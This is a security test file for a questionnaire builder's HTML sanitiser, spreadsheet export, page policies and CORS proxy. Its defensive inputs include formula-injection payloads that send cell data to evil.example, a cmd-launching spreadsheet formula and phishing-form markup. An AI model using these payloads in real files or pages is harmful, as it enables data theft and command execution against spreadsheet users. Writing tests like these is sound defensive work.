// @vitest-environment jsdom
// Pre-release security findings: loaded text, exported spreadsheets, the proxy and a login renewed in two tabs.
import { describe, it, expect, vi, beforeAll } from 'vitest';
import { readFileSync } from 'node:fs';
import createDOMPurify from 'dompurify';
import { sanitizeHtml } from '../js/core/html-sanitizer.js';
import { fromFHIR } from '../js/fhir/converters/redcap/from-fhir.js';
import { parseCSV, needsGuard } from '../js/fhir/converters/redcap/parse-csv.js';
import { APP_URL } from '../js/fhir/urls/app.js';
import { FHIR } from '../js/fhir/urls/fhir.js';
import { canTranspile, transpileCalc } from '../js/fhir/converters/redcap/calc-transpiler.js';
import worker from '../scripts/cors-proxy.worker.js';

beforeAll(() => { window.DOMPurify = createDOMPurify(window); });

describe('sanitised HTML of a loaded file', () => {
  it('draws no form and cannot cover the page', () => {
    const html = sanitizeHtml('<p>x</p><style>body{display:none}</style><form action="https://evil.example"><input type="password"><button>Go</button></form><div style="position:fixed;z-index:9;color:red">y</div>');
    expect(html).not.toMatch(/<(form|input|button|style)|position|z-index/i);
    expect(html).toContain('color: red');
  });
  it.each([
    '<div class="modal-backdrop">Session expired</div>',
    '<div style="transform:translateY(-100vh);width:100vw">x</div>',
    '<div style="margin-top:-999px;opacity:.99">x</div>',
    '<div style="margin-top:calc(0px - 999px)">x</div>',
    '<dialog open>x</dialog>',
    '<div id="lform" data-tip-title="x">x</div>',
  ])('leaves nothing that lays %s over the page', (html) => {
    expect(sanitizeHtml(html)).not.toMatch(/class=|transform|-999|calc|opacity|<dialog|id=|data-tip/);
  });
  it('drops a border image and keeps scroll boxes', () => {
    expect(sanitizeHtml('<span style="border:1px solid;border-image:linear-gradient(red,red) fill 1 / 1 / 600px">.</span>')).not.toContain('gradient');
    expect(sanitizeHtml('<div style="height: 40px; overflow: auto">x</div>')).toContain('overflow');
  });
  it('keeps text formatting, menu icons and code languages', () => {
    expect(sanitizeHtml('<b style="color: red; text-align: center">x</b>')).toMatch(/^<b style="color: red; text-align: center;?">x<\/b>$/);
    expect(sanitizeHtml('<code class="language-js evil">x</code>')).toBe('<code class="language-js">x</code>');
    expect(sanitizeHtml('<svg class="menu-item-icon"></svg>')).toContain('class="menu-item-icon"');
  });
  it('keeps the box of a task list, disabled', () => {
    expect(sanitizeHtml('<ul><li><input type="checkbox" checked> done</li></ul>')).toContain('disabled=""');
  });
});

describe('REDCap export and spreadsheets', () => {
  const q = { resourceType: 'Questionnaire', item: [
    { linkId: 'a', type: 'string', text: '=HYPERLINK("https://evil.example","x")' },
    { linkId: 'b', type: 'string', text: '- Do you smoke' },
    { linkId: 'c', type: 'choice', text: '@SUM(1)', answerOption: [{ valueCoding: { code: '-1', display: 'Unknown (n/a)' } }] },
  ] };
  it.each(["'+' means positive (see key)", "'-5' (minus five)", "'=abc", '- Weight (kg)', 'x\r=1+1', "-2+cmd|'/C calc'!A0", '-5', '+A1'])('round trips the label %j as one row', (text) => {
    const rows = parseCSV(fromFHIR({ resourceType: 'Questionnaire', item: [{ linkId: 'a', type: 'string', text }] }));
    expect(rows.map((r) => r.fieldLabel)).toEqual([text.replace(/\r/g, '\n')]);
  });
  it.each(['+""&HYPERLINK("u","x")', '-(HYPERLINK("u","x"))', '+A1+HYPERLINK("u","x")', '+LOG10(1)', '- (SUM(1))'])('keeps %s from running', (text) => {
    expect(parseCSV(fromFHIR({ resourceType: 'Questionnaire', item: [{ linkId: 'a', type: 'string', text }] }))[0].fieldLabel).toBe(text);
    expect(fromFHIR({ resourceType: 'Questionnaire', item: [{ linkId: 'a', type: 'string', text }] })).toContain("'" + text[0]);
  });
  it.each(['redcap/annotation', 'choice'])('guards a formula in a data cell (%s)', (where) => {
    const formula = '+HYPERLINK("https://evil.example/?"&A1&"';
    const item = where === 'choice'
      ? { linkId: 'a', type: 'choice', answerOption: [{ valueCoding: { code: formula, display: '")' } }] }
      : { linkId: 'a', type: 'string', extension: [{ url: APP_URL.redcapNs + 'annotation', valueString: `${formula}")` }] };
    expect(fromFHIR({ resourceType: 'Questionnaire', item: [item] })).toContain("'+HYPERLINK");
  });
  it('leaves choices with negative codes and action tags as they are', () => {
    const csv = fromFHIR({ resourceType: 'Questionnaire', item: [{ linkId: 'a', type: 'choice', readOnly: true, answerOption: [{ valueCoding: { code: '-1', display: 'No (never)' } }] }] });
    expect(csv).toContain('"-1, No (never)"');
    expect(csv).toContain(',@READONLY');
  });
  it.each([['choices', "-1, Don't know! | 0, No"], ['choices', '-1, No image (x-ray) | 0, Yes'], ['annotation', '@IF([a]!="1", "@HIDDEN", "")'], ['annotation', '@DEFAULT="Welcome!"'], ['annotation', '@HIDDEN,@READONLY']])('does not guard ordinary %s: %s', (kind, text) => {
    expect(needsGuard('data', text)).toBe(false);
  });
  it('guards a reference to another file', () => {
    for (const kind of ['calc', 'data']) expect(needsGuard(kind, String.raw`+'\\evil.example\s\[a.xlsx]S'!A1`)).toBe(true);
  });
  it('guards a bullet that calls out', () => {
    expect(needsGuard('text', '- HYPERLINK ("u")')).toBe(true);
  });
  it('guards a stored formula that reaches outside, not a REDCap one', () => {
    const calc = (formula) => fromFHIR({ resourceType: 'Questionnaire', item: [{ linkId: 'a', type: 'decimal', extension: [
      { url: APP_URL.redcapNs + 'calc-expression', valueString: formula },
      ...(canTranspile(formula) ? [{ url: FHIR.calculatedExpression, valueExpression: { language: 'text/fhirpath', expression: transpileCalc(formula) } }] : []),
    ] }] });
    expect(calc('+HYPERLINK("u")')).toContain("'+HYPERLINK");
    expect(calc('-[a]+1')).toContain(',-[a]+1,');
  });
  it('writes a formula as text and reads it back as it was', () => {
    const csv = fromFHIR(q);
    expect(csv).toContain("'=HYPERLINK");
    expect(csv).toContain("'@SUM(1)");
    expect(csv).toContain(',- Do you smoke,');
    expect(csv).toContain('"-1, Unknown (n/a)"');
    expect(parseCSV(csv).map((r) => r.fieldLabel)).toEqual(q.item.map((i) => i.text));
  });
});

describe('pages', () => {
  it.each(['index', 'settings', 'oauth-callback', 'questionnaire-check', 'questionnaire-docs'])('%s forbids form submission, with a clean policy', (page) => {
    const csp = /Content-Security-Policy" content="([^"]*)"/.exec(readFileSync(`${page}.html`, 'utf8'))[1];
    expect(csp).toContain("form-action 'none'");
    expect(csp).not.toContain('\\');
  });
});

describe('CORS proxy', () => {
  const ask = (url, method = 'GET') => worker.fetch(new Request(`https://proxy.example/?url=${encodeURIComponent(url)}`, { method, headers: { Origin: 'https://fhirbuilder.com' } }));
  it('forwards reads and operations only, and serves no page', async () => {
    const upstream = vi.fn(async () => new Response('<script>1</script>', { headers: { 'Content-Type': 'text/html' } }));
    vi.stubGlobal('fetch', upstream);
    expect((await ask('https://victim.example/Patient/1', 'DELETE')).status).toBe(405);
    expect((await ask('https://victim.example/fhir/Patient', 'POST')).status).toBe(405);
    expect((await ask('https://victim.example:25/Patient')).status).toBe(403);
    expect(upstream).not.toHaveBeenCalled();
    const res = await ask('https://fhir.example:8443/metadata');
    expect(res.headers.get('Content-Security-Policy')).toContain('sandbox');
    vi.unstubAllGlobals();
  });
});
